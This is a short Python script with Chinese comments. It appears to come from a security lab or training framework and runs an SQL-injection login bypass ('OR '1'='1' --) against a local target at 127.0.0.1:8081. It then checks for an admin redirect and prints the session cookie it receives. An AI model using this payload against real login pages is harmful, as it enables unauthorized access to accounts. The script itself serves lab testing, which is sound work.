"""真实攻击验证：向本地靶机（127.0.0.1:8081）发起 SQL 注入登录绕过。
仅连接本机回环地址，不发起任何公网请求。靶机的启停由插件在选中场景时统一
负责，这里是纯粹的攻击逻辑，不掺杂拉起靶机这类环境准备工作。
信息收集阶段（确认 /login 接口与表单字段）由 solve/web_recon.py 单独覆盖，
这里只做注入本身，避免和 recon 节点的终端输出混在一起看不出区别。"""
import http.client
import sys
import urllib.parse
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "targets"))
import common  # noqa: E402

HOST = common.HOST
PORT = 8081


def main():
    conn = http.client.HTTPConnection(HOST, PORT, timeout=3)

    payload = {"username": "' OR '1'='1' -- ", "password": "anything"}
    body = urllib.parse.urlencode(payload)
    headers = {"Content-Type": "application/x-www-form-urlencoded"}
    print(f"[*] POST http://{HOST}:{PORT}/login  body={payload}")
    conn.request("POST", "/login", body=body, headers=headers)
    resp = conn.getresponse()
    resp.read()
    location = resp.getheader("Location")
    set_cookie = resp.getheader("Set-Cookie")
    print(f"[mock->real] HTTP {resp.status}  Location={location}")
    print(f"[mock->real] Set-Cookie: {set_cookie}")

    if resp.status == 302 and location == "/admin":
        print("[+] 登录逻辑异常触发，SQL 注入绕过成功，已获得管理员会话。")
    else:
        print("[-] 登录绕过失败。")
    conn.close()


if __name__ == "__main__":
    main()
